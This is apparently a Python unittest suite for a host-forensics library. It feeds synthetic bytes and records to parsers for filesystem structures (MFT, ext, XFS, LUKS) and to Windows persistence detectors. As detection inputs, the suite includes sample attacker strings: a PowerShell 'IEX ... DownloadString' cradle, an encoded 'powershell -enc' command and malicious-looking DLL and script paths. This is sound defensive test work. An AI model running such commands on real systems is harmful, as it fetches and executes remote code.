"""Testes do lote D02 (grupo D): forense de hosts e sistemas.

Fixtures sintéticas em memória; nenhuma requisição sai para a
rede e nenhum disco real é acessado: todos os parsers recebem
bytes, texto ou registros inventados.
"""

import struct
import unittest
from datetime import datetime, timezone

from garbage_intel.errors import ValidationError
from garbage_intel.modules import antiforensics as af
from garbage_intel.modules import filesystem_layout_cand_d1 as fs
from garbage_intel.modules import fs_structures_cand_d1 as fss
from garbage_intel.modules import mobile_diagnostics_cand_d1 as mob
from garbage_intel.modules import windows_artifacts_ext_cand_d1 as win

FILETIME_2024 = 133485408000000000  # 2024-01-01 00:00:00 UTC em FILETIME
FILETIME_2024_PLUS_10S = FILETIME_2024 + 100_000_000


def filetime(dt):
    """Converte datetime UTC para FILETIME."""
    epoch = datetime(1601, 1, 1, tzinfo=timezone.utc)
    delta = dt - epoch
    return int(delta.total_seconds() * 10_000_000)


def mft_record(number, in_use=True, si_times=None, fn_times=None, name="arquivo.txt", record_size=1024):
    """Monta um registro MFT sintético com $SI e $FN."""
    si_times = si_times or (FILETIME_2024,) * 4
    fn_times = fn_times or (FILETIME_2024,) * 4
    raw = bytearray(record_size)
    raw[0:4] = b"FILE"
    struct.pack_into("<HH", raw, 4, 42, 3)
    struct.pack_into("<QHH", raw, 8, 0, 1, 1)
    flags = 0x01 if in_use else 0x00
    struct.pack_into("<HH", raw, 20, 56, flags)
    struct.pack_into("<II", raw, 24, 200, record_size)
    struct.pack_into("<QH", raw, 32, 0, 0)
    struct.pack_into("<I", raw, 44, number)
    # $STANDARD_INFORMATION (tipo 0x10), residente, conteúdo 72 bytes.
    si_content = struct.pack("<QQQQ", *si_times) + b"\x00" * 40
    si_len = 24 + len(si_content)
    struct.pack_into("<II", raw, 56, 0x10, si_len)
    raw[56 + 8] = 0
    struct.pack_into("<IH", raw, 56 + 16, len(si_content), 24)
    raw[56 + 24:56 + 24 + len(si_content)] = si_content
    # $FILE_NAME (tipo 0x30), residente.
    name_bytes = name.encode("utf-16-le")
    fn_content = (
        struct.pack("<Q", 5)
        + struct.pack("<QQ", 100, 100)
        + struct.pack("<II", 0, 0)
        + struct.pack("<QQQQ", *fn_times)
        + bytes([len(name), 1])
        + name_bytes
    )
    fn_off = 56 + si_len
    fn_len = 24 + len(fn_content)
    struct.pack_into("<II", raw, fn_off, 0x30, fn_len)
    raw[fn_off + 8] = 0
    struct.pack_into("<IH", raw, fn_off + 16, len(fn_content), 24)
    raw[fn_off + 24:fn_off + 24 + len(fn_content)] = fn_content
    struct.pack_into("<I", raw, fn_off + fn_len, 0xFFFFFFFF)
    return bytes(raw)


def ext_inode_bytes(size=1234, dtime=0):
    """Monta um inode ext sintético de 128 bytes."""
    raw = bytearray(128)
    struct.pack_into("<HHIIIII", raw, 0, 0o100644 | 0x8000, 1000, size, 1700000000, 1700000100, 1700000200, dtime)
    struct.pack_into("<HHI", raw, 24, 1000, 2, 8)
    struct.pack_into("<I", raw, 32, 0x80000)
    struct.pack_into("<I", raw, 108, 0)
    return bytes(raw)


def ext_dir_bytes(entries):
    """Monta bytes de diretório ext a partir de [(inode, tipo, nome)]."""
    out = bytearray()
    for inode, ftype, name in entries:
        name_bytes = name.encode()
        rec_len = (8 + len(name_bytes) + 3) // 4 * 4
        raw = bytearray(rec_len)
        struct.pack_into("<IHH", raw, 0, inode, rec_len, len(name_bytes))
        raw[7] = ftype
        raw[8:8 + len(name_bytes)] = name_bytes
        out.extend(raw)
    return bytes(out)


def xfs_inode_bytes():
    """Monta um inode XFS sintético de 96 bytes."""
    raw = bytearray(96)
    raw[0:2] = b"IN"
    struct.pack_into(">HBB", raw, 2, 0o100644, 3, 2)
    struct.pack_into(">I", raw, 16, 2)  # nlink
    struct.pack_into(">iIiIiI", raw, 32, 1700000000, 0, 1700000100, 0, 1700000200, 0)
    struct.pack_into(">qQ", raw, 56, 4096, 8)
    return bytes(raw)


def f2fs_superblock():
    """Monta um superblock F2FS sintético."""
    raw = bytearray(128)
    struct.pack_into("<I", raw, 0, 0xF2F52010)
    struct.pack_into("<HH", raw, 4, 1, 0)
    struct.pack_into("<IIII", raw, 8, 9, 0, 12, 9)
    struct.pack_into("<III", raw, 24, 1, 1, 0)
    struct.pack_into("<Q", raw, 36, 100000)
    struct.pack_into("<III", raw, 44, 50, 100, 10)
    return bytes(raw)


def squashfs_superblock():
    """Monta um superblock SquashFS sintético."""
    raw = bytearray(96)
    struct.pack_into("<IIIII", raw, 0, 0x73717368, 42, 1700000000, 131072, 3)
    struct.pack_into("<HHHHHH", raw, 20, 4, 17, 0, 1, 4, 0)
    struct.pack_into("<QQ", raw, 32, 1, 99999)
    struct.pack_into("<QQQ", raw, 48, 1000, 2000, 3000)
    struct.pack_into("<QQQ", raw, 72, 4000, 5000, 6000)
    return bytes(raw)


def luks1_header():
    """Monta um cabeçalho LUKS1 sintético com 1 slot ativo."""
    raw = bytearray(592)
    raw[0:6] = b"LUKS\xba\xbe"
    struct.pack_into(">H", raw, 6, 1)
    raw[8:8 + 7] = b"aes-xts"
    raw[40:40 + 11] = b"xts-plain64"
    raw[72:72 + 6] = b"sha256"
    struct.pack_into(">II", raw, 104, 4096, 32)
    struct.pack_into(">I", raw, 164, 100000)
    raw[168:168 + 36] = b"11111111-2222-3333-4444-555555555555"
    struct.pack_into(">I", raw, 208, 0xAC71F3)
    struct.pack_into(">I", raw, 212, 50000)
    struct.pack_into(">I", raw, 248, 8)
    struct.pack_into(">I", raw, 252, 4000)
    struct.pack_into(">I", raw, 256, 0x0000DEAD)
    return bytes(raw)


def cmmm_block(entry_hash, data_size):
    """Monta um bloco CMMM sintético com payload."""
    header = b"CMMM" + struct.pack("<IQQ", 24, entry_hash, data_size)
    return header + b"\xAA" * data_size


def recycle_i_file(path, size, deletion_filetime):
    """Monta um arquivo $I da Lixeira sintético."""
    return struct.pack("<QQQ", 1, size, deletion_filetime) + path.encode("utf-16-le")


class TestFilesystemLayoutMft(unittest.TestCase):
    def test_parse_mft_slack_encontra_registro_em_slack(self):
        aligned = mft_record(1)
        slack = mft_record(2, in_use=False)
        data = aligned + b"\x00" * 100 + slack + b"\x00" * 500
        result = fs.parse_mft_slack(data)
        self.assertEqual(result["slack_count"], 1)
        self.assertEqual(result["records"][0]["record_number"], 2)
        self.assertEqual(result["aligned_count"], 1)

    def test_parse_mft_slack_sem_registro(self):
        result = fs.parse_mft_slack(b"\x00" * 2048)
        self.assertEqual(result["total_found"], 0)

    def test_parse_mft_slack_record_size_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_mft_slack(b"FILE" + b"\x00" * 100, record_size=1000)

    def test_parse_mft_deleted_entries_bytes(self):
        data = mft_record(1) + mft_record(2, in_use=False) + mft_record(3, in_use=False)
        result = fs.parse_mft_deleted_entries(data)
        self.assertEqual(result["count"], 2)
        self.assertEqual([d["record_number"] for d in result["deleted"]], [2, 3])

    def test_parse_mft_deleted_entries_dicts(self):
        result = fs.parse_mft_deleted_entries([
            {"record_number": 1, "in_use": True},
            {"record_number": 2, "in_use": False, "file_name": {"name": "x.txt"}},
        ])
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["deleted"][0]["file_name"], "x.txt")

    def test_parse_mft_filename_attributes_compara_si_fn(self):
        data = mft_record(1)
        result = fs.parse_mft_filename_attributes(data)
        self.assertEqual(result["count"], 1)
        entry = result["entries"][0]
        self.assertEqual(entry["file_name"], "arquivo.txt")
        self.assertEqual(entry["differences"], [])

    def test_parse_mft_filename_attributes_divergencia(self):
        si = (FILETIME_2024,) * 4
        fn = (FILETIME_2024_PLUS_10S,) * 4
        data = mft_record(1, si_times=si, fn_times=fn)
        result = fs.parse_mft_filename_attributes(data)
        self.assertEqual(result["mismatch_count"], 1)
        self.assertIn("creation", result["entries"][0]["differences"])

    def test_detect_mft_timestomping_flagra_divergencia(self):
        si = (FILETIME_2024,) * 4
        fn = (FILETIME_2024_PLUS_10S,) * 4
        data = mft_record(1, si_times=si, fn_times=fn)
        result = fs.detect_mft_timestomping(data)
        self.assertEqual(result["count"], 1)
        self.assertIn("creation_diverges_si_fn", result["flagged"][0]["reasons"])

    def test_detect_mft_timestomping_sem_anomalia(self):
        result = fs.detect_mft_timestomping(mft_record(1))
        self.assertEqual(result["count"], 0)

    def test_detect_mft_timestomping_tolerancia_negativa(self):
        with self.assertRaises(ValidationError):
            fs.detect_mft_timestomping(mft_record(1), tolerance_seconds=-1)


class TestFilesystemLayoutUsnAds(unittest.TestCase):
    def test_parse_usn_reason_codes(self):
        result = fs.parse_usn_reason_codes(0x101)
        self.assertIn("FILE_CREATE", result["names"])
        self.assertIn("DATA_OVERWRITE", result["names"])

    def test_parse_usn_reason_codes_hex_string(self):
        result = fs.parse_usn_reason_codes("0x200")
        self.assertEqual(result["names"], ["FILE_DELETE"])

    def test_parse_usn_reason_codes_bits_desconhecidos(self):
        result = fs.parse_usn_reason_codes(0x08000000)
        self.assertEqual(result["names"], [])
        self.assertEqual(result["unknown_bits"], "0x08000000")

    def test_parse_usn_reason_codes_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_usn_reason_codes("zz")
        with self.assertRaises(ValidationError):
            fs.parse_usn_reason_codes(-1)

    def test_parse_usn_deleted_files(self):
        result = fs.parse_usn_deleted_files([
            {"file_name": "a.txt", "reason": 0x200},
            {"file_name": "b.txt", "reason": 0x100},
            {"file_name": "c.txt", "reason": ["FILE_DELETE", "CLOSE"]},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual([d["file_name"] for d in result["deleted"]], ["a.txt", "c.txt"])

    def test_parse_usn_deleted_files_sem_nome_ignora(self):
        result = fs.parse_usn_deleted_files([{"reason": 0x200}])
        self.assertEqual(result["count"], 0)

    def test_parse_ntfs_ads_inventory_dicts(self):
        result = fs.parse_ntfs_ads_inventory([
            {"path": "C:\\a.txt", "stream": "Zone.Identifier", "size_bytes": 26},
            {"path": "C:\\b.txt", "stream": "evil.exe", "size_bytes": 5000},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)
        self.assertIn("executable_stream", result["suspicious"][0]["reasons"])

    def test_parse_ntfs_ads_inventory_texto(self):
        result = fs.parse_ntfs_ads_inventory("C:\\a.txt:Zone.Identifier 26\nC:\\b.txt:segredo 100\n")
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["total_bytes"], 126)

    def test_parse_ntfs_ads_inventory_linha_invalida(self):
        with self.assertRaises(ValidationError):
            fs.parse_ntfs_ads_inventory("linha sem tamanho\n")

    def test_parse_ntfs_quota_records(self):
        result = fs.parse_ntfs_quota_records([
            {"sid": "S-1-5-21-1", "bytes_used": 500, "limit_bytes": 1000, "warning_bytes": 400},
            {"sid": "S-1-5-21-2", "bytes_used": 2000, "limit_bytes": 1000},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["over_limit_count"], 1)
        self.assertTrue(result["quotas"][0]["over_warning"])
        self.assertFalse(result["quotas"][0]["over_limit"])

    def test_parse_ntfs_quota_records_sid_faltando(self):
        with self.assertRaises(ValidationError):
            fs.parse_ntfs_quota_records([{"bytes_used": 10}])

    def test_parse_ntfs_reparse_points(self):
        result = fs.parse_ntfs_reparse_points([
            {"path": "C:\\link", "tag": 0xA000000C, "target": "C:\\alvo"},
            {"path": "C:\\junc", "tag": "0xA0000003", "target": "D:\\dados"},
            {"path": "C:\\x", "tag": 0x12345678},
        ])
        self.assertEqual(result["count"], 3)
        self.assertEqual(result["reparse_points"][0]["type"], "SYMLINK")
        self.assertEqual(result["reparse_points"][1]["type"], "JUNCTION")
        self.assertEqual(result["unknown_tag_count"], 1)

    def test_parse_ntfs_object_ids(self):
        guid = "11111111-2222-3333-4444-555555555555"
        result = fs.parse_ntfs_object_ids([{"object_id": guid, "file_name": "a.txt"}])
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["object_ids"][0]["object_id"], guid)

    def test_parse_ntfs_object_ids_guid_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_ntfs_object_ids([{"object_id": "nao-um-guid"}])


class TestFilesystemLayoutUnix(unittest.TestCase):
    def test_parse_ext_inode(self):
        result = fs.parse_ext_inode(ext_inode_bytes())
        self.assertEqual(result["file_type"], "regular")
        self.assertEqual(result["size_bytes"], 1234)
        self.assertEqual(result["uid"], 1000)
        self.assertEqual(result["links_count"], 2)
        self.assertFalse(result["deleted"])

    def test_parse_ext_inode_excluido(self):
        result = fs.parse_ext_inode(ext_inode_bytes(dtime=1700000300))
        self.assertTrue(result["deleted"])
        self.assertIsNotNone(result["dtime"])

    def test_parse_ext_inode_curto(self):
        with self.assertRaises(ValidationError):
            fs.parse_ext_inode(b"\x00" * 10)

    def test_parse_ext_directory(self):
        data = ext_dir_bytes([(2, 2, "pasta"), (11, 1, "arq.txt")])
        result = fs.parse_ext_directory(data)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["entries"][1]["name"], "arq.txt")
        self.assertEqual(result["entries"][0]["file_type"], "directory")

    def test_parse_ext_directory_vazio(self):
        # bytes vazios devem ser rejeitados
        with self.assertRaises(ValidationError):
            fs.parse_ext_directory(b"")

    def test_parse_xfs_inode(self):
        result = fs.parse_xfs_inode(xfs_inode_bytes())
        self.assertEqual(result["magic"], "IN")
        self.assertEqual(result["size_bytes"], 4096)
        self.assertEqual(result["nblocks"], 8)
        self.assertEqual(result["nlink"], 2)
        self.assertTrue(result["mtime"].startswith("2023-11-14"))

    def test_parse_xfs_inode_magic_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_xfs_inode(b"XX" + b"\x00" * 94)

    def test_parse_xfs_journal(self):
        rec1 = struct.pack(">IIII", 0xFEEDBABE, 1, 2, 32) + b"\x00" * 16
        rec2 = struct.pack(">IIII", 0xFEEDBABE, 2, 2, 16)
        result = fs.parse_xfs_journal(rec1 + rec2)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["records"][1]["cycle"], 2)

    def test_parse_xfs_journal_sem_magic(self):
        result = fs.parse_xfs_journal(b"\x00" * 64)
        self.assertEqual(result["count"], 0)

    def test_parse_f2fs_superblock(self):
        result = fs.parse_f2fs_superblock(f2fs_superblock())
        self.assertEqual(result["magic"], "0xF2F52010")
        self.assertEqual(result["sector_size"], 512)
        self.assertEqual(result["block_size"], 4096)
        self.assertEqual(result["segment_count"], 100)
        self.assertEqual(result["block_count"], 100000)

    def test_parse_f2fs_superblock_magic_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_f2fs_superblock(b"\x00" * 128)

    def test_parse_squashfs_metadata(self):
        result = fs.parse_squashfs_metadata(squashfs_superblock())
        self.assertEqual(result["magic"], "hsqs")
        self.assertEqual(result["inodes"], 42)
        self.assertEqual(result["compression"], "xz")
        self.assertEqual(result["version"], "4.0")
        self.assertEqual(result["bytes_used"], 99999)

    def test_parse_squashfs_metadata_magic_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_squashfs_metadata(b"\x00" * 96)


class TestFilesystemLayoutOutros(unittest.TestCase):
    def test_parse_overlayfs_layers_opcoes(self):
        result = fs.parse_overlayfs_layers("lowerdir=/a:/b,upperdir=/u,workdir=/w")
        self.assertEqual(result["lowerdir"], ["/a", "/b"])
        self.assertEqual(result["upperdir"], "/u")
        self.assertEqual(result["layer_count"], 3)

    def test_parse_overlayfs_layers_proc_mounts(self):
        result = fs.parse_overlayfs_layers("overlay / overlay rw,relatime,lowerdir=/l,upperdir=/u,workdir=/w 0 0")
        self.assertEqual(result["lowerdir"], ["/l"])
        self.assertTrue(result["has_upper"])

    def test_parse_overlayfs_layers_vazio(self):
        with self.assertRaises(ValidationError):
            fs.parse_overlayfs_layers("   ")

    def test_parse_docker_overlay(self):
        result = fs.parse_docker_overlay([
            {"container_id": "abc", "layer_id": "l1", "path": "/var/lib/docker/overlay2/l1", "size_bytes": 100},
            {"container_id": "abc", "layer_id": "l2", "path": "/var/lib/docker/overlay2/l2", "size_bytes": 200},
            {"container_id": "def", "layer_id": "l1", "path": "/var/lib/docker/overlay2/l9", "size_bytes": 50},
        ])
        self.assertEqual(result["container_count"], 2)
        self.assertEqual(result["containers"]["abc"]["layer_count"], 2)
        self.assertEqual(result["containers"]["abc"]["total_bytes"], 300)

    def test_parse_docker_overlay_texto(self):
        result = fs.parse_docker_overlay("abc l1 /var/lib/docker/overlay2/l1 100\n")
        self.assertEqual(result["container_count"], 1)

    def test_parse_luks_header_luks1(self):
        result = fs.parse_luks_header(luks1_header())
        self.assertEqual(result["format"], "LUKS1")
        self.assertEqual(result["cipher"], "aes-xts")
        self.assertEqual(result["hash_spec"], "sha256")
        self.assertEqual(result["active_slots"], 1)
        self.assertEqual(result["key_slots"][0]["state"], "active")
        self.assertEqual(result["key_slots"][1]["state"], "disabled")

    def test_parse_luks_header_luks2(self):
        raw = bytearray(256)
        raw[0:4] = b"SKUL"
        struct.pack_into("<H", raw, 4, 2)
        struct.pack_into("<QQ", raw, 8, 16384, 7)
        raw[168:168 + 36] = b"11111111-2222-3333-4444-555555555555"
        result = fs.parse_luks_header(bytes(raw))
        self.assertEqual(result["format"], "LUKS2")
        self.assertEqual(result["version"], 2)
        self.assertEqual(result["seqid"], 7)

    def test_parse_luks_header_magic_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_luks_header(b"NOTLUKS" + b"\x00" * 600)

    def test_parse_cryptsetup_status(self):
        text = "/dev/mapper/dados is active.\n  type:    LUKS1\n  cipher:  aes-xts-plain64\n  keysize: 256 bits\n  device:  /dev/sda2\n  size:    100000 sectors\n  mode:    read/write\n"
        result = fs.parse_cryptsetup_status(text)
        self.assertEqual(result["status"]["type"], "LUKS1")
        self.assertEqual(result["status"]["keysize"], 256)
        self.assertEqual(result["status"]["device"], "/dev/sda2")

    def test_parse_cryptsetup_status_vazio(self):
        with self.assertRaises(ValidationError):
            fs.parse_cryptsetup_status("sem dois pontos aqui")

    def test_parse_bcache_config(self):
        result = fs.parse_bcache_config([
            {"name": "cache0", "type": "cache", "cache_mode": "writeback", "state": "active"},
            {"name": "bdev0", "type": "backing", "cache_mode": "writeback", "state": "active"},
        ])
        self.assertEqual(result["cache_count"], 1)
        self.assertEqual(result["backing_count"], 1)
        self.assertEqual(result["cache_modes"], ["writeback"])

    def test_parse_bcache_config_tipo_invalido(self):
        with self.assertRaises(ValidationError):
            fs.parse_bcache_config([{"name": "x", "type": "outro"}])

    def test_parse_mdadm_detail(self):
        text = (
            "/dev/md0:\n"
            "        Version : 1.2\n"
            "  Creation Time : Mon Jan  1 00:00:00 2024\n"
            "     Raid Level : raid1\n"
            "     Array Size : 1000000 (976.56 MiB)\n"
            "  Used Dev Size : 1000000 (976.56 MiB)\n"
            "   Raid Devices : 2\n"
            "  Total Devices : 2\n"
            "    Persistence : Superblock is persistent\n"
            "    Update Time : Mon Jan  1 00:00:00 2024\n"
            "          State : clean\n"
            " Active Devices : 2\n"
            "Working Devices : 2\n"
            " Failed Devices : 0\n"
            "  Spare Devices : 0\n"
            "           Name : host:0\n"
            "           UUID : 11111111:22222222:33333333:44444444\n"
            "         Events : 10\n"
            "    Number   Major   Minor   RaidDevice State\n"
            "       0       8        0        0      active sync   /dev/sda1\n"
            "       1       8       16        1      active sync   /dev/sdb1\n"
        )
        result = fs.parse_mdadm_detail(text)
        self.assertEqual(result["array"]["raid_level"], "raid1")
        self.assertEqual(result["array"]["raid_devices"], 2)
        self.assertEqual(result["device_count"], 2)
        self.assertEqual(result["devices"][1]["state"], "active sync /dev/sdb1")

    def test_parse_snapper_snapshots_texto(self):
        text = (
            " # | Type   | Pre # | Date                      | User | Cleanup | Description           | Userdata\n"
            "---+--------+-------+---------------------------+------+---------+-----------------------+---------\n"
            "0  | single |       | Mon Jan  1 00:00:00 2024 | root |         | current               |\n"
            "1  | pre    |       | Mon Jan  1 01:00:00 2024 | root | number  | antes da atualização  |\n"
        )
        result = fs.parse_snapper_snapshots(text)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["snapshots"][1]["description"], "antes da atualização")

    def test_parse_timeshift_snapshots_texto(self):
        text = (
            "Num     Name                  Tags  Description\n"
            "0       2024-01-01_00-00-00   O     primeiro backup\n"
            "1       2024-01-02_00-00-00   D     backup diário\n"
        )
        result = fs.parse_timeshift_snapshots(text)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["snapshots"][0]["tags"], "O")

    def test_parse_orphan_inodes(self):
        result = fs.parse_orphan_inodes(
            [{"inode": 2, "nlink": 1}, {"inode": 11, "nlink": 1}, {"inode": 12, "nlink": 0}],
            [{"inode": 2, "name": "pasta"}, {"inode": 99, "name": "fantasma"}],
        )
        self.assertEqual(result["orphan_count"], 1)
        self.assertEqual(result["orphans"][0]["inode"], 11)
        self.assertEqual(result["dangling_count"], 1)
        self.assertEqual(result["dangling_references"][0]["inode"], 99)

    def test_parse_orphan_inodes_sem_orfaos(self):
        result = fs.parse_orphan_inodes(
            [{"inode": 2, "nlink": 1}],
            [{"inode": 2, "name": "pasta"}],
        )
        self.assertEqual(result["orphan_count"], 0)
        self.assertEqual(result["dangling_count"], 0)


TASK_XML = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><URI>\\MinhaTarefa</URI></RegistrationInfo>
  <Triggers>
    <TimeTrigger><StartBoundary>2024-01-01T09:00:00</StartBoundary><Enabled>true</Enabled></TimeTrigger>
    <LogonTrigger><Enabled>true</Enabled><UserId>DOMINIO\\usuario</UserId><Delay>PT30S</Delay></LogonTrigger>
  </Triggers>
  <Settings><Hidden>false</Hidden></Settings>
  <Actions><Exec><Command>C:\\Windows\\System32\\notepad.exe</Command></Exec></Actions>
</Task>
"""

TASK_XML_HIDDEN = """<?xml version="1.0"?>
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers><TimeTrigger><StartBoundary>2024-01-01T03:00:00</StartBoundary></TimeTrigger></Triggers>
  <Settings><Hidden>true</Hidden></Settings>
</Task>
"""


class TestWindowsPowershellWmiDns(unittest.TestCase):
    def test_parse_powershell_script_blocks(self):
        events = [
            {"event_id": 4104, "timestamp": "2024-01-01T00:00:00Z", "user": "alvo",
             "script_block_text": "Get-Process | Select-Object Name"},
            {"event_id": 4104, "script_block_text": "IEX (New-Object Net.WebClient).DownloadString('http://exemplo.test/x')"},
            {"event_id": 4103, "script_block_text": "ignorado"},
        ]
        result = win.parse_powershell_script_blocks(events)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)
        self.assertFalse(result["script_blocks"][0]["suspicious"])
        self.assertIn("iex", result["script_blocks"][1]["obfuscation_signals"])

    def test_parse_powershell_script_blocks_base64_longo(self):
        script = "FromBase64String('" + "QUJD" * 40 + "')"
        result = win.parse_powershell_script_blocks([{"event_id": 4104, "script_block_text": script}])
        self.assertTrue(result["script_blocks"][0]["suspicious"])
        self.assertIn("long_base64", result["script_blocks"][0]["obfuscation_signals"])

    def test_parse_powershell_script_blocks_entrada_invalida(self):
        with self.assertRaises(ValidationError):
            win.parse_powershell_script_blocks("nao-lista")

    def test_parse_powershell_module_logging(self):
        result = win.parse_powershell_module_logging([
            {"event_id": 4103, "user": "alvo", "module_name": "Microsoft.PowerShell.Management",
             "commands": ["Get-ChildItem", "IEX $x"]},
            {"event_id": 4104, "module_name": "ignorado"},
        ])
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["module_logging"][0]["module"], "Microsoft.PowerShell.Management")
        self.assertEqual(result["suspicious_count"], 1)

    def test_parse_wmi_activity_events(self):
        result = win.parse_wmi_activity_events([
            {"event_id": 5860, "consumer": "CmdConsumer", "namespace": "root\\subscription"},
            {"event_id": 5857, "operation": "ExecQuery", "message": "erro no provedor"},
            {"event_id": 4624, "message": "ignorado"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["wmi_activity"][0]["kind"], "consumer_registered")
        self.assertEqual(result["suspicious_count"], 2)

    def test_parse_dns_client_events(self):
        result = win.parse_dns_client_events([
            {"event_id": 3008, "query_name": "exemplo.com", "query_type": "A"},
            {"event_id": 3010, "query_name": "falha.test", "result": "DNS_ERROR"},
            {"event_id": 4624, "query_name": "ignorado"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["failure_count"], 1)
        self.assertEqual(result["dns_events"][0]["kind"], "query")


class TestWindowsStartupTasks(unittest.TestCase):
    def test_parse_startup_folder_entries(self):
        result = win.parse_startup_folder_entries([
            {"user": "alvo", "path": "C:\\Users\\alvo\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk",
             "target": "C:\\Windows\\System32\\notepad.exe"},
            {"user": "alvo", "path": "C:\\Users\\alvo\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\b.lnk",
             "target": "C:\\Users\\alvo\\AppData\\Local\\Temp\\evil.ps1"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)
        self.assertIn("script_target", result["entries"][1]["reasons"])

    def test_parse_startup_folder_entries_sem_usuario(self):
        with self.assertRaises(ValidationError):
            win.parse_startup_folder_entries([{"path": "C:\\x.lnk"}])

    def test_parse_scheduled_task_triggers_xml(self):
        result = win.parse_scheduled_task_triggers(TASK_XML)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["task_name"], "\\MinhaTarefa")
        kinds = [t["type"] for t in result["triggers"]]
        self.assertEqual(kinds, ["TimeTrigger", "LogonTrigger"])
        self.assertEqual(result["triggers"][0]["details"]["StartBoundary"], "2024-01-01T09:00:00")

    def test_parse_scheduled_task_triggers_dict(self):
        result = win.parse_scheduled_task_triggers({
            "name": "Tarefa",
            "triggers": [{"type": "EventTrigger", "enabled": True, "details": {"Query": "x"}}],
        })
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["triggers"][0]["type"], "EventTrigger")

    def test_parse_scheduled_task_triggers_xml_invalido(self):
        with self.assertRaises(ValidationError):
            win.parse_scheduled_task_triggers("<Task><Triggers>")

    def test_parse_hidden_scheduled_tasks(self):
        result = win.parse_hidden_scheduled_tasks([
            {"name": "Visivel", "hidden": False, "enabled": True},
            {"name": "Oculta", "hidden": True, "enabled": True},
            {"name": "Desativada", "hidden": False, "enabled": False},
            {"name": "ViaXml", "xml": TASK_XML_HIDDEN},
        ])
        self.assertEqual(result["count"], 4)
        self.assertEqual(result["flagged_count"], 3)
        self.assertIn("hidden", result["tasks"][3]["reasons"])

    def test_parse_hidden_scheduled_tasks_sem_nome(self):
        with self.assertRaises(ValidationError):
            win.parse_hidden_scheduled_tasks([{"hidden": True}])


class TestWindowsServicesWmi(unittest.TestCase):
    def test_parse_service_dlls(self):
        result = win.parse_service_dlls([
            {"service_name": "Spooler", "service_dll": "C:\\Windows\\System32\\spoolsv.dll"},
            {"service_name": "EvilSvc", "service_dll": "C:\\Users\\Public\\evil.dll"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)
        self.assertIn("suspicious_location", result["services"][1]["reasons"])

    def test_parse_service_dlls_sem_nome(self):
        with self.assertRaises(ValidationError):
            win.parse_service_dlls([{"service_dll": "C:\\x.dll"}])

    def test_parse_service_recovery_actions_strings(self):
        result = win.parse_service_recovery_actions([
            {"service_name": "Svc", "actions": ["Restart the Service (60000 ms)", "Run a Program (30000 ms)"]},
        ])
        self.assertEqual(result["services"][0]["action_count"], 2)
        self.assertEqual(result["services"][0]["actions"][0]["action"], "Restart the Service")
        self.assertEqual(result["services"][0]["actions"][0]["delay_ms"], 60000)

    def test_parse_service_recovery_actions_dicts(self):
        result = win.parse_service_recovery_actions([
            {"service_name": "Svc", "actions": [{"action": "Restart", "delay_ms": 5000}]},
        ])
        self.assertEqual(result["services"][0]["actions"][0]["delay_ms"], 5000)

    def test_parse_wmi_event_consumers(self):
        result = win.parse_wmi_event_consumers([
            {"name": "Bom", "class": "CommandLineEventConsumer",
             "command_line": "C:\\Windows\\System32\\notepad.exe"},
            {"name": "Ruim", "class": "ActiveScriptEventConsumer",
             "command_line": "powershell -enc QUJDQUJDQUJD"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)

    def test_parse_wmi_event_consumers_sem_classe(self):
        with self.assertRaises(ValidationError):
            win.parse_wmi_event_consumers([{"name": "X"}])

    def test_parse_wmi_filters_bindings(self):
        result = win.parse_wmi_filters_bindings([
            {"kind": "filter", "name": "F1", "query": "SELECT * FROM __InstanceModificationEvent"},
            {"kind": "binding", "filter": "F1", "consumer": "C1"},
            {"kind": "binding", "filter": "F2", "consumer": "C2"},
        ])
        self.assertEqual(result["filter_count"], 1)
        self.assertEqual(result["binding_count"], 2)
        self.assertEqual(result["orphan_binding_count"], 1)

    def test_parse_wmi_filters_bindings_invalido(self):
        with self.assertRaises(ValidationError):
            win.parse_wmi_filters_bindings([{"kind": "binding", "filter": "F1"}])


class TestWindowsPersistence(unittest.TestCase):
    def test_parse_com_hijack_indicators(self):
        result = win.parse_com_hijack_indicators([
            {"clsid": "{11111111-1111-1111-1111-111111111111}", "inproc_server32": "C:\\Windows\\System32\\shell32.dll"},
            {"clsid": "{22222222-2222-2222-2222-222222222222}", "inproc_server32": "C:\\Users\\Public\\evil.dll"},
            {"clsid": "{33333333-3333-3333-3333-333333333333}"},
        ])
        self.assertEqual(result["count"], 3)
        self.assertEqual(result["suspicious_count"], 2)
        self.assertIn("no_server_dll", result["entries"][2]["reasons"])

    def test_parse_ifeo_entries(self):
        result = win.parse_ifeo_entries([
            {"image_name": "notepad.exe"},
            {"image_name": "svchost.exe", "debugger": "C:\\Temp\\dbg.exe"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)
